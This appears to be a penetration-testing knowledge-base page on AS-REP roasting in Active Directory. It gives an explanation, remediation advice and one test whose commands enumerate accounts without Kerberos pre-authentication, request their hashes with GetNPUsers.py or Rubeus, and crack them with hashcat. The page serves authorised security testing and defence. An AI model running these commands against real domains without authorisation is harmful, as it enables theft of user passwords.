[Home](../README.md) / [Active Directory](README.md) / Active Directory: Kerberos

# AS-REP roasting

| Reference | Details |
|---|---|
| **Summary** | Accounts without Kerberos pre-authentication return data that can be cracked offline. |
| **Impact** | Offline recovery of a user's password, even without a domain account. |
| **Typical severity** | Medium to High |
| **CWE** | [CWE-521](https://cwe.mitre.org/data/definitions/521.html), [CWE-522](https://cwe.mitre.org/data/definitions/522.html) |
| **Tools** | GetNPUsers.py, Rubeus, Hashcat |
| **Remediation** | Require Kerberos pre-authentication for all accounts. |
| **Practice** | 1 step-by-step test |

## What it is

Normally a user proves the password before the DC sends a ticket. If **Do not require Kerberos preauthentication** is set, the DC sends encrypted data to anyone who asks. No SPN is needed.

## Tests

Select a test to open its steps.

<details>
<summary><b>Test 1: Find and test affected accounts</b></summary>

**Goal:** Find accounts with the setting and check their passwords.

**Method:** List the accounts, request the data and test it offline.

**Steps**

1. With an account on Windows:

```powershell
Get-DomainUser -PreauthNotRequired | Select samaccountname,useraccountcontrol
```

2. From Linux, with a list of names and no account:

```bash
GetNPUsers.py example.local/ -dc-ip DC_IP -no-pass -usersfile valid-users.txt -format hashcat -outputfile asrep.txt
```

3. Or with Rubeus:

```cmd
Rubeus.exe asreproast /user:USER /nowrap /format:hashcat
```

4. Test offline:

```bash
hashcat -m 18200 asrep.txt wordlist.txt
```

5. Report the setting even if the password is not found.

</details>

## Mitigation

- Remove the setting from all accounts.
- Use long passwords where an old application needs it.
- Review the setting regularly.

---

Previous: [Kerberoasting](08-kerberoasting.md) | Next: [Kerberos delegation](10-kerberos-delegation.md)
